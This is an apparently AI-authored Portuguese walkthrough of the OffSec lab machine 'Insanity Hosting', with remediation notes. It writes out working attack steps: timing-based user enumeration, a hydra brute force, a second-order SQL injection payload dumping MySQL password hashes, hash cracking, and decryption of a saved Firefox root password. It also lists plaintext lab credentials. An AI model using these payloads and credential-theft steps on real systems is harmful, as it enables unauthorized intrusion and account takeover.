---
tags: [pentest, ctf, writeup, "OffSec-PG", "second-order-sqli", "firefox-creds"]
alvo: "192.168.159.124"
hostname: "insanityhosting.vm"
plataforma: "OffSec"
servico: "Apache/PHP custom monitoring app + MySQL(root) + vsftpd"
cve: ""
nivel: "Medium"
status: "rooted"
data: "2026-08-20"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Insanity Hosting (192.168.159.124)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `nmap_192.168.159.124.txt` (scan detalhado), `firefox_logins.json` (perfil Firefox de elliot com a credencial de root cifrada).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 21/ftp(anon) · 22/ssh · 80/http (app "monitoring")
  → Enum web → painel /monitoring/ (login PHP) + enum de usuários por timing (admin, otis)
    → hydra SSH → otis:123456 (auth OK mas shell nologin) — mesma senha loga no painel
      → Second-order SQLi no campo "name" (dispara no cron de e-mail de host offline; DB user = root)
        → dump mysql.user → hash de elliot → crack → elliot:elliot123 → SSH (user)
          → Privesc: perfil Firefox de elliot → firefox_decrypt → root:S8Y389KJqWpJuSwFqFZHwfZ3GnegUa
            → su - root → root
```

**Resumo executivo (2-3 linhas):** máquina ensina três coisas: (1) enumeração de usuários por *timing* (o bcrypt só roda para user existente → resposta mais lenta); (2) **SQL injection de segunda ordem** — a entrada é armazenada de forma segura mas re-usada sem sanitização numa segunda query (a geração de e-mail de alerta), com o usuário do banco sendo `root`; (3) reuso de credenciais guardadas no **Firefox** para escalar a root. Foothold = brute do painel + SQLi → creds de `elliot`. Privesc = senha de root salva no navegador.

---

## Como pensar neste alvo

- **Observação inicial:** só 3 portas; a 80 serve um site institucional estático mas com um sub-app `/monitoring/` (login próprio) e FTP anônimo com `pub` vazio.
- **Restrição:** FTP anônimo é chroot e vazio (isca); o login do `/monitoring/` não tem bypass trivial de SQLi nem LFI no parâmetro `page` (é whitelist).
- **Pergunta ofensiva:** "quais usuários existem no painel e essa senha reaparece em outro serviço?"
- **Hipótese:** o login diferencia user válido de inválido pelo tempo (hash só é calculado para user existente) → dá pra enumerar e depois brutar.
- **Teste → resultado:** timing confirmou `admin` e `otis` (~0.49s vs ~0.28s). `hydra` SSH quebrou `otis:123456`. otis tem shell nologin, mas a senha entra no painel → dentro dele mora a SQLi de segunda ordem.

---

## Conceitos para iniciante total

### Enumeração de usuários por *timing* (time-based user enumeration)

- **O que é:** deduzir se um usuário existe medindo o tempo de resposta do login.
- **Por que o bug existe:** o código só executa a verificação de hash (bcrypt = propositalmente lenta) **quando encontra** o usuário no banco. Para user inexistente ele responde na hora. Essa diferença de tempo vaza a existência da conta.
- **Efeito prático:** monto uma lista de usuários válidos sem precisar de senha, restringindo o alvo do brute-force.
- **Analogia:** bater numa porta e reparar que só respondem "quem é?" (demorando) nas casas habitadas; as vazias ficam em silêncio imediato.

### SQL Injection de segunda ordem (second-order SQLi)

- **O que é:** injeção onde o payload **não** dispara no momento em que é inserido, e sim depois, quando o dado guardado é reusado por outra parte do sistema numa query construída de forma insegura.
- **Por que o bug existe:** o `INSERT` inicial usa *prepared statement* (seguro), então testes clássicos na hora do cadastro não acusam nada. Mas outro processo — aqui, o cron que gera o e-mail de "servidor caiu" — concatena o campo `name` salvo direto numa nova consulta SQL.
- **Efeito prático:** com o usuário do banco sendo `root`, a UNION me dá leitura de `mysql.user` (hashes) e potencial escrita de arquivo (`INTO OUTFILE`).
- **Analogia:** deixar um bilhete "inofensivo" na recepção; dias depois um funcionário lê esse bilhete em voz alta num microfone que executa comandos — o estrago acontece na leitura, não na entrega.

### Credenciais salvas no Firefox (`key4.db` + `logins.json`)

- **O que é:** o Firefox guarda logins cifrados em `logins.json`, com a chave protegida em `key4.db`. Sem *master password*, qualquer um com os dois arquivos os decifra.
- **Por que o bug existe:** a cifra (3DES/AES via NSS) é derivada de uma senha-mestra vazia → a "proteção" é só ofuscação.
- **Efeito prático:** roubando o perfil de `elliot`, recupero a senha de `root` em texto claro (estava salva para o Webmin em `https://localhost:10000`).
- **Analogia:** um cofre cuja combinação está escrita num papel dentro do próprio cofre destrancado.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.159.124` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname (se houver) | `echo "192.168.159.124 insanityhosting.vm" \| sudo tee -a /etc/hosts` |
| Ferramentas usadas | `nmap, curl, whatweb, feroxbuster, gobuster, sqlmap, hydra, sshpass, firefox_decrypt` |
| Wordlists | `/usr/share/wordlists/rockyou.txt`, `/usr/share/seclists/Discovery/Web-Content/common.txt` |

> ⚠️ Variáveis (`<IP_ALVO>`, `<IP_TUN0>`) só aparecem AQUI. No corpo uso os valores reais `192.168.159.124` / `192.168.45.183`.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.159.124
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre as 65535 portas | Não perder serviço em porta alta |
| `--open` | Só portas abertas | Reduz ruído |
| `-T5 --min-rate=5000` | Timing agressivo, ≥5000 pps | Lab, prioriza velocidade |
| `-Pn` | Pula ping | Host filtra ICMP |
| `-n` | Sem DNS | Evita atraso |

**Saída obtida:**

```
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

**O que observar:** 21 (FTP), 22 (SSH), 80 (HTTP). Superfície pequena → o web é o caminho provável.

**Decisão tomada:** seguir para a etapa 2 com `-p21,22,80`.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p21,22,80 -sC -sV -oN /tmp/nmap_192.168.159.124.txt 192.168.159.124
```

**Saída obtida (resumo — completa em `Artefatos/nmap_192.168.159.124.txt`):**

```
21/tcp open  ftp     vsftpd 3.0.2
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
22/tcp open  ssh     OpenSSH 7.4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.6 ((CentOS) PHP/7.2.33)
|_http-title: Insanity - UK and European Servers
```

**O que observar:**
- `ftp-anon` → login anônimo liberado (mas passivo bloqueado por firewall — usar modo ativo).
- `http-title` "Insanity" + `PHP/7.2.33` no CentOS → app PHP custom.

**Decisão tomada:** enumerar FTP anônimo e o web em paralelo.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar a stack e a superfície real de ataque.

```bash
# FTP anônimo (modo ATIVO — o passivo é bloqueado pelo firewall do alvo)
curl -s --ftp-port - "ftp://anonymous:anonymous@192.168.159.124/"
curl -sI http://192.168.159.124 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.159.124
```

| Comando | Objetivo |
|---|---|
| `curl --ftp-port -` | Força FTP em modo ativo (PASV/EPSV falham: "Não há rota para o host") |
| `curl -sI` | Só cabeçalhos HTTP |
| `whatweb` | Fingerprint por assinaturas |

**Saída obtida:**

```
# FTP: drwxr-xr-x  2 0  0  6 Apr 01 2020 pub   (pub vazio → isca)
# whatweb:
http://192.168.159.124 [200 OK] Apache[2.4.6], Bootstrap, Email[hello@insanityhosting.vm],
  HTTPServer[CentOS][Apache/2.4.6 (CentOS) PHP/7.2.33], PHP[7.2.33],
  Title[Insanity - UK and European Servers]
```

> Achado-chave: domínio `insanityhosting.vm`. Adicionado ao `/etc/hosts`.

**Enumeração de diretórios (o sub-app não estava óbvio na home):**

```bash
feroxbuster -u http://192.168.159.124/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php,txt -t 100 -C 404,403
```

**Saída obtida (relevante):**

```
301  http://192.168.159.124/monitoring  =>  /monitoring/
```

**Enumerando `/monitoring/`** (redireciona para `login.php`; e o diretório `class/` está listável):

```bash
feroxbuster -u http://192.168.159.124/monitoring/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x php -t 100 -C 404,403
curl -s http://192.168.159.124/monitoring/class/
```

```
Index of /monitoring/class
  database.php   1.5K   ← contém as credenciais do MySQL (PHP executa → 0 bytes via web)
  ping.php       9.3K   ← executor do "ping"/status (rodado por cron)
  user.php       1.4K
```

**O que observar manualmente:** o painel usa `index.php?page=modify&name=...` e `index.php?page=new` para cadastrar servidores monitorados (campos `name` + `ipAddress`). O `page` é **whitelist** (qualquer outro valor → "Error"), então não há LFI ali.

**Decisão tomada:** o login não cai por SQLi/LFI direto → atacar por **enumeração de usuário + brute** e depois procurar SQLi de segunda ordem nos campos do painel.

---

## Fase 3 — Exploração / Foothold

### 3.1 — Enumeração de usuários por timing

**Hipótese/Objetivo:** o login diferencia user válido pelo tempo (bcrypt só p/ user existente)?

```bash
for u in admin otis root support insanity manager; do
  t=$(curl -s -o /dev/null -w "%{time_total}" "http://192.168.159.124/monitoring/index.php" \
      --data "username=$u&password=x"); echo "$u: ${t}s"
done
```

**Saída obtida:**

```
admin: 0.48s      ← válido (roda bcrypt)
otis:  0.48s      ← válido
root:  0.27s      ← inexistente
support/insanity/manager: ~0.27s
```

**O que observar:** `admin` e `otis` existem no painel.

### 3.2 — Brute-force de senha (hydra) — foothold da credencial

> Regra do CLAUDE.md: brute-force sempre com **hydra**.

```bash
hydra -l otis -P /usr/share/wordlists/rockyou.txt ssh://192.168.159.124 -t 4 -I -f
```

**Saída obtida:**

```
[22][ssh] host: 192.168.159.124   login: otis   password: 123456
```

**Confirmação (não é falso-positivo):**

```bash
sshpass -p '123456'   ssh otis@192.168.159.124 id   # → "This account is currently not available." (shell nologin)
sshpass -p 'wrongpw'  ssh otis@192.168.159.124 id   # → "Permission denied" (prova que a senha é real)
```

**Decisão tomada:** otis é nologin no SSH, mas a **mesma senha loga no painel**:

```bash
curl -s -i -c /tmp/otis.cookie "http://192.168.159.124/monitoring/index.php" \
  --data "username=otis&password=123456" | grep -i location
# → Location: index.php   (dashboard — sucesso)
```

### 3.3 — Confirmar o vetor real: Second-order SQLi no campo `name`

> P4/P5 do CLAUDE.md — antes de insistir, provar o vetor.

Testes descartados primeiro (documentados em [Troubleshooting](#troubleshooting-real)): SQLi no login, LFI no `page`, command injection no `ipAddress` — **todos negativos**. O `INSERT` de servidor é *prepared* (aspa simples é armazenada literalmente, sem erro).

O vetor confirmado (via writeup de referência `blog.bravosec.net/posts/PG-Play-InsanityHosting`): o campo **`name`** é reusado sem sanitização pelo **cron que gera o e-mail de servidor offline**. Basta cadastrar um servidor com IP inalcançável (fica `DOWN`) e `name` contendo a UNION; quando o cron monta o e-mail, a injeção executa. Como o usuário do banco é `root`, extrai-se `mysql.user`.

**Payload (contexto de aspa dupla, 4 colunas — a query de e-mail é `SELECT 1,2,3,(...)`):**

```
test3" UNION ALL SELECT 1,2,3,(SELECT GROUP_CONCAT(user,'|',password,'|',authentication_string) FROM mysql.user);#
```

**Credenciais recuperadas** (`/monitoring/settings/config.php` + `mysql.user`):

```
$databaseUsername = 'root';
$databasePassword = 'AesBeery8g9JLcWW';

elliot : 5A5749F309CAC33B27BA94EE02168FA3C3E7A3E9   (MySQL hash — mysql_native_password)
```

**Crack do hash MySQL:**

```bash
hashcat -m 300 elliot.hash /usr/share/wordlists/rockyou.txt   # -m 300 = MySQL4.1/SHA1
# → 5A5749F309CAC33B27BA94EE02168FA3C3E7A3E9:elliot123
```

### 3.4 — Shell como elliot

```bash
sshpass -p 'elliot123' ssh elliot@192.168.159.124 'id; hostname'
```

**Saída obtida:**

```
uid=1003(elliot) gid=1003(elliot) grupos=1003(elliot)
insanityhosting.vm
```

**Decisão tomada:** shell como `elliot` → estabilizar e enumerar (atenção ao `.mozilla` e `.ssh` no home).

---

## Fase 4 — Pós-exploração

```bash
id && whoami && hostname
ls -la ~
```

**Saída obtida:**

```
uid=1003(elliot) ...
drwx------. .mozilla     ← perfil Firefox (credenciais salvas!)
drwx------. .ssh
lrwxrwxrwx  .bash_history -> /dev/null
-rw-r--r--  local.txt
```

**Flag de usuário:**

```bash
cat ~/local.txt
```

```
cafd0d5e74899519253d3f8b36065242
```

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l`. Aqui o vetor foi credencial salva no navegador.

O `.mozilla` no home de um usuário de serviço é sempre suspeito. Extraí o perfil e decifrei as senhas salvas.

**1. Localizar o perfil e copiar os 2 arquivos pequenos (`key4.db` + `logins.json`):**

```bash
sshpass -p 'elliot123' ssh elliot@192.168.159.124 \
  'find ~/.mozilla -name key4.db'    # → .../firefox/esmhp32w.default-default/key4.db
sshpass -p 'elliot123' scp elliot@192.168.159.124:'~/.mozilla/firefox/esmhp32w.default-default/{key4.db,logins.json}' .
```

O `logins.json` já revela o alvo da credencial:

```
"hostname":"https://localhost:10000"   ← Webmin (serviço de admin local, roda como root)
"encryptedUsername": "...", "encryptedPassword": "..."
```

**2. Decifrar com `firefox_decrypt`** (o NSS do Kali era incompatível → rodei a versão python2 **no próprio alvo**, que tem o NSS casado):

```bash
scp firefox_decrypt_0.7.0.py elliot@192.168.159.124:/tmp/fd2.py
sshpass -p 'elliot123' ssh elliot@192.168.159.124 \
  'python2 /tmp/fd2.py ~/.mozilla/firefox/esmhp32w.default-default < /dev/null'
```

**Saída obtida:**

```
Website:   https://localhost:10000
Username: 'root'
Password: 'S8Y389KJqWpJuSwFqFZHwfZ3GnegUa'
```

**3. Escalar — a senha do Webmin é a senha de `root` do sistema:**

```bash
sshpass -p 'elliot123' ssh -T elliot@192.168.159.124 \
  "echo 'S8Y389KJqWpJuSwFqFZHwfZ3GnegUa' | su - root -c 'id; cat /root/proof.txt'"
```

**Saída obtida:**

```
uid=0(root) gid=0(root) groups=0(root)
```

**Flag de root:**

```bash
cat /root/proof.txt
```

```
9576d51bd01af032ca3a8d8b131686d1
```

---

## Alternativa visual com Burp Suite

**🖥️ Na interface (jeito humano):**
1. Firefox com proxy `127.0.0.1:8080`.
2. Logar no painel como `otis:123456`; ir em **Add New** e cadastrar um servidor.
3. Interceptar o POST em Proxy → Intercept; enviar ao Repeater (Ctrl+R).
4. Trocar o campo `name` pelo payload `test3" UNION ALL SELECT 1,2,3,(SELECT GROUP_CONCAT(...) FROM mysql.user);#` e o `ipAddress` por um IP inalcançável (ex.: `10.255.255.1`) para o host ficar `DOWN`.
5. Indicador de sucesso: no ciclo do cron de e-mail, a UNION executa e os hashes de `mysql.user` vazam pela query de geração do alerta.

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s -b /tmp/otis.cookie "http://192.168.159.124/monitoring/index.php?page=new" \
  --data-urlencode 'name=test3" UNION ALL SELECT 1,2,3,(SELECT GROUP_CONCAT(user,0x7c,password) FROM mysql.user);#' \
  --data-urlencode 'ipAddress=10.255.255.1'
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| FTP anônimo lista `pub` mas transferência trava | Modo passivo bloqueado pelo firewall ("Não há rota para o host") | `curl --ftp-port -` (modo ativo) — mas `pub` estava vazio (isca) |
| `admin' -- -` no login → sempre `Location: login.php` | Login não é SQL-injetável (query parametrizada) | Trocar para enumeração por timing + brute |
| `?page=/etc/passwd` e `php://filter` → "Error" (5 bytes) | `page` é whitelist (só `modify`/`new`) | Descartar LFI |
| Injeção `; id` / reverse shell no `ipAddress` não conecta | O `ping` roda via cron com sanitização; o campo vulnerável é `name`, não `ipAddress` | Migrar para SQLi de segunda ordem no `name` |
| otis autentica no SSH mas "account not available" | Shell é `/sbin/nologin` | Reusar a senha no painel web (mesmo credencial) |
| `firefox_decrypt` local → "Couldn't initialize NSS" | libnss do Kali incompatível com o perfil | Rodar a versão python2 do script **no alvo** (NSS casado) |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Enum de usuário por timing | bcrypt só executa para usuário existente | Verificar sempre um hash "dummy" mesmo para user inexistente (tempo constante) |
| Senha fraca `otis:123456` | Sem política de senha | Exigir senhas fortes + rate-limit/lockout no login |
| Second-order SQLi (`name`) | Query de geração de e-mail concatena dado armazenado sem *prepared statement* | Parametrizar **todas** as queries, inclusive as de processos batch/cron |
| DB app roda como `root` | Privilégio excessivo do usuário MySQL | Usuário dedicado com o mínimo de privilégios (sem `FILE`, sem acesso a `mysql.*`) |
| Senha de root salva no Firefox | Reuso de senha + armazenamento em navegador sem master password | Não salvar credenciais de admin no navegador; senhas distintas por serviço |

---

## Glossário

- **Second-order SQLi** — injeção que dispara quando o dado armazenado é reusado por outra query, não no momento da inserção.
- **User enumeration por timing** — inferir existência de conta pela diferença de tempo de resposta.
- **bcrypt** — função de hash de senha propositalmente lenta (dificulta brute-force offline).
- **nologin** — shell (`/sbin/nologin`) que autentica mas nega sessão interativa.
- **vsftpd** — servidor FTP; modo *passivo* usa porta de dados alta negociada (bloqueável por firewall), modo *ativo* o servidor conecta de volta.
- **`INTO OUTFILE`** — cláusula MySQL que grava o resultado num arquivo do servidor (requer privilégio `FILE`).
- **key4.db / logins.json** — par de arquivos do Firefox: chave protegida + logins cifrados.
- **firefox_decrypt** — ferramenta que decifra `logins.json` usando `key4.db` (NSS).
- **Webmin** — painel web de administração de sistema (porta 10000), normalmente com privilégios de root.
- **CVE** — identificador público de vulnerabilidade conhecida.
- **RCE** — execução de código arbitrário no alvo.
- **GTFOBins** — catálogo de binários abusáveis para escapar restrições (https://gtfobins.github.io).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Enum de usuário por timing antes do brute (reduz o alvo)
- [x] Vetor confirmado no alvo antes de insistir (SQLi login/LFI/cmdi descartados por teste)
- [x] Nomes reais dos campos de formulário inspecionados no HTML (`name`, `ipAddress`, `originalName`)
- [x] Brute-force feito com **hydra** (padrão do CLAUDE.md)
- [x] `.mozilla` fora de padrão investigado no privesc
- [x] Flags localizadas e conteúdo lido (`local.txt`, `proof.txt`)
- [x] Artefatos salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap portas (21,22,80) → nmap versões
  → curl FTP(anon, isca) + whatweb → app "Insanity" + /monitoring/ (login PHP)
    → timing user-enum (admin, otis) → hydra SSH → otis:123456
      → mesma senha loga no painel → second-order SQLi no campo "name" (cron de e-mail, DB=root)
        → dump mysql.user → elliot:elliot123 (hashcat -m 300) → SSH (user: local.txt)
          → perfil Firefox de elliot → firefox_decrypt → root:S8Y389KJqWpJuSwFqFZHwfZ3GnegUa
            → su - root → root (proof.txt)
```
